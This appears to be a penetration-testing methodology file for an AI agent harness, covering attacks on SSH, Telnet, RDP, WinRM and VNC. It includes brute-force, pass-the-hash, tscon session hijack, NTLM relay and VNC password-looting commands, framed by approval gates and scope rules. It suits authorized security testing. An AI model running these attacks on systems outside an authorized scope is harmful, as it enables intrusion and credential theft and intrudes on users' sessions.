
# Internal Remote-Access Services — Interactive Foothold

Scope/ROE and severity caveats: see `internal-methodology`. File-specific:
credential brute-forcing against these services risks lockout and is loud. SSH's
tunneling/pivoting use (vs attacking the SSH service itself) → `references/pivot-ssh-builtin.md`.

## SSH

```bash
ssh -v $TARGET                              # enumerate accepted auth types from debug output
nc -vn $TARGET 22                            # banner grab
ssh-keyscan -t rsa $TARGET                   # dump host key
nmap -p22 -sV --script ssh2-enum-algos $TARGET  # weak cipher/algo audit
ssh-audit -p 22 $TARGET
```

**Brute force** (lockout risk on domain-backed SSH — flag before running):

```bash
hydra -l $USER -P $WORDLIST -s 22 -t 4 ssh $TARGET

# user enumeration (timing-based, version-dependent)
msfconsole -x "use scanner/ssh/ssh_enumusers; set RHOSTS $TARGET; run"   # exec-safe form: `references/exec-safe-tools.md`
```
Private-key brute forcing applies when a key is recovered but passphrase-
protected — feed it to `john`/`hashcat` after `ssh2john`.

## Telnet

```bash
nc -nv $TARGET 23                            # banner grab
nmap -p23 -sVC --script "*telnet* and safe" $TARGET
```

**Passwordless / common-credential auth** — some Telnet deployments allow
connecting with just a username, or use default admin/admin-class creds;
try these before brute-forcing.

**Brute force**:

```bash
nmap -p23 --script telnet-brute $TARGET      # guesses logins: check the lockout policy first
hydra -l root -P telnet-betterdefaultpasslist.txt $TARGET telnet
```

## RDP

```bash
nmap -p3389 -sV --script rdp-enum-encryption $TARGET   # NLA/encryption level
xfreerdp /v:$TARGET /u:$USER /p:$PASS                  # Linux interactive GUI — screen lane, rules/core.md §5b
rdesktop $TARGET -u $USER -p $PASS                     # alternative client (same screen lane)
```

**Brute force**: `hydra -l $USER -P $WORDLIST rdp://$TARGET` — RDP lockout
policies are usually aggressive; flag before running.

**BlueKeep** (CVE-2019-0708) — pre-auth RCE in older RDP implementations
lacking NLA; crash-prone, treat as exploitative and flag before attempting.
Once authenticated, local escalation on the host is `skill_ref('windows-host-methodology', 'windows-privesc')`'s territory.

### Restricted Admin mode and pass-the-hash

This is a post-credential **lateral-movement** path, not a way to turn a hash into ordinary user SSO.
Prerequisites on the destination are NLA/RDP access, an account in the local **Administrators** group,
and Restricted Admin support. The destination registry value
`HKLM\SYSTEM\CurrentControlSet\Control\Lsa\DisableRestrictedAdmin` (`REG_DWORD`) as **0** enables the
required delegation of non-exportable credentials. Query the existing value first; absence is not proof
of support. Creating or changing it is a gated `state-change`: register the change with
`record_fixture`, and record the previous value/absence plus its `record_cleanup` restoration before
touching it.

```cmd
rem Read-only when run in an approved shell on the destination
reg.exe query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin

rem Only after the explicit registry-change approval; restore the recorded prior state afterwards
reg.exe add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f
```

Use the recovered NT hash through the existing interactive screen lane:

```bash
xfreerdp /v:$TARGET /u:$USER /d:$DOMAIN /pth:$NTHASH
```

Check the provisioned binary's help — `/pth` support and the `xfreerdp`/`xfreerdp3` name vary by build.

Restricted Admin changes downstream identity: no user SSO or multi-hop
RDP, and outbound connections use the remote computer's identity rather than delegating the user's
reusable credential. Protected Users and policy that blocks NTLM can also prevent NT-hash logon. A hash
or password on a client command line can be exposed in local process/history telemetry; keep it out of
the ledger and use the harness's approved credential-reference handling.

### RDP session hijack with `tscon` (explicit user-session gate)

Attaching to another person's desktop is not routine credential validation. It touches their live
session, can disconnect the source session and can expose whatever is open on that desktop. Require an
explicit `state-change` approval naming the host, source session ID, destination session, permitted
screen evidence and restoration plan. Record the session transition with `record_fixture` and the
restoration with `record_cleanup`. Use an existing approved SYSTEM shell; do not create a service or
persistence just to obtain one.

```cmd
quser.exe
query.exe session
rem From the approved SYSTEM session: attach the recorded source ID to the current named session
tscon.exe <SOURCE_SESSION_ID> /dest:<CURRENT_SESSION_NAME>
```

Where SYSTEM has the required Full Control/Connect permission, this can attach without the other user's
password. Otherwise it requires Full Control or Connect permission and a password for a different user's
session, and the console session cannot be the connection target. Treat old `tscon <id> /dest:console` examples as version-dependent, not the default. Record the
before/after `quser` state and use only the approved screen-lane capture; then restore/disconnect exactly
as approved without logging off the user or opening their files. Session connect/disconnect events and
the changed `quser` ownership/source are detection points.

### RDP credential exposure

A normal CredSSP RDP login can leave reusable credentials or derivatives on the destination; an
attacker controlling that host can recover and reuse them after the user disconnects. Restricted Admin
avoids delegating those credentials but removes user SSO. Remote Credential Guard stores no reusable
credential on the destination and connects over Kerberos only, but it redirects authentication requests to
the client: whoever controls the destination acts as the user while the session lasts and for a limited time
after, and can ask the client for NTLM responses that reduce to the NT hash, so it does not make a
compromised jump host safe. Account for this when choosing where to use a recovered privileged credential
and when assessing that host's blast radius: later inbound administrator RDP sessions
are a credential-collection opportunity, not merely screen access. Harvesting from an existing session,
the Remote Credential Guard method included, belongs to
`skill_ref('windows-host-methodology', 'windows-cred-stores')` and retains its credential-access gate.

## WinRM

```bash
nmap -p5985,5986 -sV $TARGET                 # 5985 HTTP, 5986 HTTPS
```

**Through the harness (non-interactive, one-shot):**

```bash
# netexec — single commands
nxc winrm $TARGET -u $USER -p $PASS -x 'whoami'             # cmd
nxc winrm $TARGET -u $USER -p $PASS -X 'Get-Process'        # PowerShell
nxc winrm $TARGET -u $USER -H $HASH -x 'whoami'             # pass-the-hash
```

**Interactive — run in a session** (`session_open`, then `session_send` the
command, `session_read` the output). `evil-winrm` and `Enter-PSSession` are
interactive shells; `roles/handler.md` "Work the loop, stop at the boundaries": never over one-off `exec`:

```bash
evil-winrm -i $TARGET -u $USER -p $PASS
evil-winrm -i $TARGET -u $USER -H $HASH      # pass-the-hash
```
```powershell
Enter-PSSession -ComputerName $TARGET -Credential $CRED   # native PSRemoting
```

Requires valid credentials with WinRM access rights (local Administrators
or `Remote Management Users` group).

### Relaying a login to WinRM over HTTPS

**Assumption:** TLS makes 5986 the safe listener. Over HTTP (5985) WinRM encrypts each message with
the session key, which a relay does not hold, so a relayed login there runs nothing. Over HTTPS it relies on TLS
alone, so a relayed NTLM login works where channel binding does not stop it: `CbtHardeningLevel` `None`, or
`Relaxed` with an authentication that carries no binding (NTLMv1 and some clients).

**Signal:** a 5986 listener (not created by default), NTLMv1 allowed, and a machine or account you can coerce
that may use WinRM there. Look, from a provided shell: `winrm get winrm/config/service/auth` on the target
(`Relaxed` is the default) and `LmCompatibilityLevel` on the machine to coerce.

**Test:** `ntlmrelayx.py -t winrms://<host>` (impacket 0.13 and later; its start-up lines name the `WINRMS`
protocol client when it is there); coercion and relay are gated as in `skill_ref('ad-methodology', 'relay-ntlm')`,
and a command run is `state-change`.

**Proof:** a shell as the relayed account.

**Not it:** only 5985; `Strict`; NTLMv2 from a Windows client, which sends the binding (the default case).

**Siblings:** any HTTPS service that takes NTLM and checks no binding.

## VNC

Ports 5900+ (`:0` = 5900, `:1` = 5901, …). Often weak or no password;
control of the remote desktop is a direct foothold.

```bash
nmap -p5900-5901 --script vnc-info,vnc-title,realvnc-auth-bypass $TARGET
hydra -P passwords.txt vnc://$TARGET                  # VNC auth is password-only
vncviewer $TARGET::5900
```

No auth → connect straight in. CVE-2006-2369 (RealVNC 4.1.1) is a full auth
bypass. A stored `~/.vnc/passwd` uses a **fixed DES key**, so any recovered
`passwd` file decrypts to cleartext (`vncpwd`/`vncpasswd -d`) — loot it once on
a host and reuse across the estate.

## Citrix ICA (1494/2598)

```bash
nmap -p1494,2598 -sV $TARGET               # ICA / CGP (session reliability gateway)
```

1494 is the ICA listener, 2598 wraps it in CGP. Without a StoreFront/web front end, enumeration is thin: banner + version, then treat StoreFront/NetScaler Gateway/Workspace as web surfaces. Valid credentials to a published desktop = GUI access via the screen lane below.

## noVNC / Guacamole web consoles

A browser VNC/RDP/SSH console (noVNC on 6080+ or behind a reverse proxy, Apache Guacamole on
8080/8443) is a web app that ends in a screen: check the web surface first (`httpx`,
default credentials on the Guacamole login, known CVEs), and treat an unauthenticated noVNC
websocket as direct desktop control — a finding, not a lead.

## Harness screen lane

The harness detects screen surfaces from the map (a `screen surfaces:` line in your spawn
brief: RDP/VNC/X11/Citrix and friends) but that informs, it never forces. Screen work runs
through the `screen` helper (`spawn_helper(role="screen", surface="<host>", …)`): hand it one objective (try this
credential, capture this login screen) and any approved credential reference; it drives the
pod display (`gui_rdp`/`gui_vnc` + screenshots, `rules/core.md` §5b) on a vision model and
hands back what it saw with screenshot evidence paths. The gates apply unchanged: a session
with a recovered credential is `cred-use`, changing the remote system is `state-change`,
lockout-risk brute force is `noise`. Check the service without the screen first (the scripts
above); use it when you have a reason.

## Next steps

An interactive session or credential from any of these hands off to
`skill_ref('windows-host-methodology', 'windows-privesc')`/`skill_ref('linux-host-methodology', 'linux-privesc')` for local escalation, or
`references/credential-reuse.md` / `references/pivot-ssh-builtin.md` to tunnel onward and reuse the credential across
sibling hosts. In a domain context, harvested creds feed `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`).
See `internal-methodology` for overall sequencing.
